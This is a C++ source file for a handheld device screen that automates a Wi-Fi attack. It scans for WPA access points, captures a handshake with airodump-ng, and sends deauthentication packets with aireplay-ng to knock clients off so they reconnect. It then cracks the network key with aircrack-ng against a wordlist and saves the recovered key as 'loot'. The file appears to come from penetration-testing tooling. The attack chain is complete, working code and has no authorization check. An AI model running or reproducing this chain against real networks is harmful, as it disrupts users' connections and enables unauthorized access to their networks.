/*
 * SPDX-FileCopyrightText: 2026 M5Stack Technology CO LTD
 *
 * SPDX-License-Identifier: MIT
 */

#include "handshake_crack_screen.h"

#include "asset_manager.h"
#include "bindings.h"
#include "capabilities.h"
#include "focus_list.h"
#include "loot.h"
#include "network.h"
#include "theme.h"
#include "wifi_monitor.h"
#include "wordlists.h"

#include <algorithm>
#include <cctype>
#include <sstream>

namespace screen {
namespace {

std::string lower(std::string value) {
    std::transform(value.begin(), value.end(), value.begin(), [](unsigned char c) {
        return static_cast<char>(std::tolower(c));
    });
    return value;
}

} // namespace

HandshakeCrackScreen::HandshakeCrackScreen(ModuleContext& context) : ModuleScreen(context) {}

HandshakeCrackScreen::~HandshakeCrackScreen() {
    stop_module();
}

void HandshakeCrackScreen::start_module() {
    if (!platform::binary_exists("airodump-ng") || !platform::binary_exists("aireplay-ng") ||
        !platform::binary_exists("aircrack-ng")) {
        set_state(State::Unavailable, "`airodump-ng`/`aireplay-ng`/`aircrack-ng` not installed (package: aircrack-ng).");
        return;
    }
    interface_ = platform::pick_monitor_interface();
    if (interface_.empty()) {
        interface_ = platform::default_route_interface();
    }
    if (interface_.empty()) {
        set_state(State::Unavailable, "No wireless interface found.");
        return;
    }
    stopped_ = false;
    scan_output_.clear();
    output_.clear();
    aps_.clear();
    set_state(State::Running, "");
    phase_ = Phase::Scan;
    if (status_label_) {
        lv_label_set_text(status_label_, ("Scanning for WPA APs on " + interface_ + " ...").c_str());
    }
    const std::string script =
        "export PATH=\"$PATH:/usr/local/sbin:/usr/sbin:/sbin\"; ip link set " + interface_ +
        " up 2>/dev/null || true; timeout 30 iw dev " + interface_ + " scan 2>&1";
    if (!runner_.start({"/bin/sh", "-c", script}, &HandshakeCrackScreen::on_output_trampoline, this, {}, true)) {
        set_state(State::Failed, "Could not start scan.");
    }
}

void HandshakeCrackScreen::stop_module() {
    if (stopped_) {
        return;
    }
    stopped_ = true;
    runner_.stop();
    if (!monitor_iface_.empty()) {
        platform::cleanup_monitor(interface_, monitor_iface_);
        monitor_iface_.clear();
    }
    phase_ = Phase::Idle;
}

void HandshakeCrackScreen::build_module(lv_obj_t* module_area) {
    const lv_font_t* font = assets().load_standard_font(10, app::StandardFontWeight::Regular);
    const lv_font_t* face = font ? font : &lv_font_montserrat_10;

    status_label_ = lv_label_create(module_area);
    lv_obj_set_pos(status_label_, 4, 1);
    lv_obj_set_width(status_label_, 312);
    lv_obj_set_height(status_label_, 14);
    lv_label_set_long_mode(status_label_, LV_LABEL_LONG_DOT);
    lv_obj_set_style_text_font(status_label_, face, 0);
    reactive::bind_theme(status_label_, view_model().dark_mode_subject(), reactive::ThemeRole::Text);

    list_ = std::make_unique<view::widgets::FocusList>(module_area, view_model(), assets(), group());
    list_->build();
    lv_obj_set_height(list_->root(), 92);
    lv_obj_align(list_->root(), LV_ALIGN_TOP_MID, 0, 16);
    list_->set_on_activate([this](int32_t index) {
        if (phase_ == Phase::ApList && index >= 0 && static_cast<std::size_t>(index) < aps_.size()) {
            start_capture(static_cast<std::size_t>(index));
        }
    });

    result_label_ = lv_label_create(module_area);
    lv_obj_set_pos(result_label_, 4, 18);
    lv_obj_set_size(result_label_, 312, 88);
    lv_label_set_long_mode(result_label_, LV_LABEL_LONG_WRAP);
    lv_obj_set_style_text_font(result_label_, face, 0);
    reactive::bind_theme(result_label_, view_model().dark_mode_subject(), reactive::ThemeRole::Text);
    lv_obj_add_flag(result_label_, LV_OBJ_FLAG_HIDDEN);
}

void HandshakeCrackScreen::on_output_trampoline(void* owner, const std::string& text, bool exited) {
    static_cast<HandshakeCrackScreen*>(owner)->on_output(text, exited);
}

void HandshakeCrackScreen::on_output(const std::string& text, bool exited) {
    if (stopped_) {
        return;
    }
    if (phase_ == Phase::Scan) {
        if (scan_output_.size() < 512 * 1024) {
            scan_output_ += text;
        }
        if (exited) {
            populate_aps();
        }
        return;
    }
    if (phase_ == Phase::Capture) {
        if (output_.size() < 64 * 1024) {
            output_ += text;
        }
        if (exited) {
            // Capture finished (user stopped it or it ended): try the kick.
            start_kick();
        }
        return;
    }
    if (phase_ == Phase::Kick) {
        if (output_.size() < 64 * 1024) {
            output_ += text;
        }
        if (exited) {
            start_crack();
        }
        return;
    }
    if (phase_ == Phase::Crack) {
        if (output_.size() < 512 * 1024) {
            output_ += text;
        }
        if (result_label_) {
            lv_obj_remove_flag(result_label_, LV_OBJ_FLAG_HIDDEN);
            std::string tail = output_;
            if (tail.size() > 600) {
                tail = tail.substr(tail.size() - 600);
            }
            lv_label_set_text(result_label_, tail.c_str());
        }
        if (exited) {
            phase_ = Phase::Done;
            const std::string lowered = lower(output_);
            if (lowered.find("key found") != std::string::npos ||
                lowered.find("password:") != std::string::npos) {
                if (status_label_) {
                    lv_label_set_text(status_label_, "WPA PSK recovered");
                }
                if (result_label_) {
                    std::ostringstream out;
                    out << "HANDSHAKE CAPTURED + CRACKED\n\n" << output_.substr(output_.size() > 500 ? output_.size() - 500 : 0)
                        << "\n\nCap: " << cap_prefix_ << "-01.cap";
                    lv_label_set_text(result_label_, out.str().c_str());
                }
                const std::string path = platform::new_loot_path("wifi", "cracked_psk", ".txt");
                platform::write_loot_text(path, output_);
            }
            else {
                if (status_label_) {
                    lv_label_set_text(status_label_, "No PSK recovered");
                }
                if (result_label_) {
                    std::string tail = output_;
                    if (tail.size() > 600) {
                        tail = tail.substr(tail.size() - 600);
                    }
                    lv_label_set_text(result_label_, ("No handshake captured or PSK not in wordlist.\n\n" + tail).c_str());
                }
            }
        }
        return;
    }
}

void HandshakeCrackScreen::populate_aps() {
    aps_ = model::parse_iw_scan(scan_output_);
    // Only WPA-class APs can yield a crackable handshake.
    aps_.erase(std::remove_if(aps_.begin(),
                              aps_.end(),
                              [](const model::ApInfo& ap) { return lower(ap.security).find("wpa") == std::string::npos; }),
               aps_.end());
    std::stable_sort(aps_.begin(), aps_.end(), [](const model::ApInfo& a, const model::ApInfo& b) {
        return a.signal_dbm > b.signal_dbm;
    });
    show_aps();
}

void HandshakeCrackScreen::show_aps() {
    if (list_) {
        list_->clear();
    }
    if (aps_.empty()) {
        set_state(State::Failed, "No WPA-class APs found in the scan.");
        return;
    }
    phase_ = Phase::ApList;
    set_state(State::Running, "");
    if (status_label_) {
        lv_label_set_text(status_label_, "WPA APs (best signal first) - ENTER to capture:");
    }
    if (list_) {
        for (const model::ApInfo& ap : aps_) {
            std::ostringstream row;
            row << ap.bssid << "  ch" << ap.channel << "  " << ap.signal_dbm << " dBm  " << ap.security;
            list_->add_row(ap.ssid.empty() ? ap.bssid : ap.ssid, row.str());
        }
        list_->focus_selected();
    }
}

void HandshakeCrackScreen::start_capture(std::size_t ap_index) {
    selected_ap_ = ap_index;
    const model::ApInfo& ap = aps_[ap_index];
    target_bssid_ = ap.bssid;
    target_channel_ = ap.channel;
    cap_prefix_ = platform::new_loot_prefix("wifi", "handshake");
    if (cap_prefix_.empty()) {
        set_state(State::Failed, "Loot directory is not writable.");
        return;
    }
    monitor_iface_ = platform::attack_monitor_start(interface_);
    if (monitor_iface_.empty()) {
        // Fall back to an existing monitor interface if one is present.
        monitor_iface_ = platform::find_monitor_interface(interface_);
    }
    if (monitor_iface_.empty() || !platform::is_valid_interface_name(monitor_iface_)) {
        set_state(State::Failed, "Could not create monitor interface on " + interface_ + ".");
        return;
    }
    phase_ = Phase::Capture;
    stopped_ = false;
    if (status_label_) {
        lv_label_set_text(status_label_, ("Capturing handshake from " + target_bssid_ + " (ch" +
                                          std::to_string(target_channel_) + ") on " + monitor_iface_ + " ...").c_str());
    }
    // Bounded capture: 60s. The kick below forces the handshake.
    const std::vector<std::string> argv = {"airodump-ng", "--band", "abg", "--channel",
                                           std::to_string(target_channel_), "--bssid", target_bssid_,
                                           "-w", cap_prefix_, monitor_iface_};
    if (!runner_.start(argv, &HandshakeCrackScreen::on_output_trampoline, this, {}, true)) {
        set_state(State::Failed, "Could not start airodump-ng.");
    }
}

void HandshakeCrackScreen::start_kick() {
    if (stopped_) {
        return;
    }
    phase_ = Phase::Kick;
    if (status_label_) {
        lv_label_set_text(status_label_, "Deauth kick (5 deauths) ...");
    }
    // 5 deauth packets forces the client to re-auth and hands airodump the
    // EAPOL handshake.
    const std::vector<std::string> argv = {"aireplay-ng", "--deauth", "5", "-a", target_bssid_, monitor_iface_};
    if (!runner_.start(argv, &HandshakeCrackScreen::on_output_trampoline, this, {}, true)) {
        set_state(State::Failed, "Could not start deauth kick.");
    }
}

void HandshakeCrackScreen::start_crack() {
    if (stopped_) {
        return;
    }
    phase_ = Phase::Crack;
    const std::string wordlist = platform::find_wordlist();
    if (wordlist.empty()) {
        set_state(State::Failed,
                  "No wordlist. Run the Wi-Fi attack screen's wordlist download first, or set THREATMATRIX_WORDLIST.");
        return;
    }
    if (status_label_) {
        lv_label_set_text(status_label_, "Cracking with aircrack-ng ...");
    }
    const std::string cap = cap_prefix_ + "-01.cap";
    const std::vector<std::string> argv = {"aircrack-ng", "-w", wordlist, cap};
    if (!runner_.start(argv, &HandshakeCrackScreen::on_output_trampoline, this, {}, false)) {
        set_state(State::Failed, "Could not start aircrack-ng.");
    }
}

void HandshakeCrackScreen::append_log(const std::string& text) {
    if (output_.size() < 512 * 1024) {
        output_ += text;
    }
}

std::unique_ptr<ModuleScreen> create_handshake_crack_screen(ModuleContext& context) {
    return std::make_unique<HandshakeCrackScreen>(context);
}

} // namespace screen
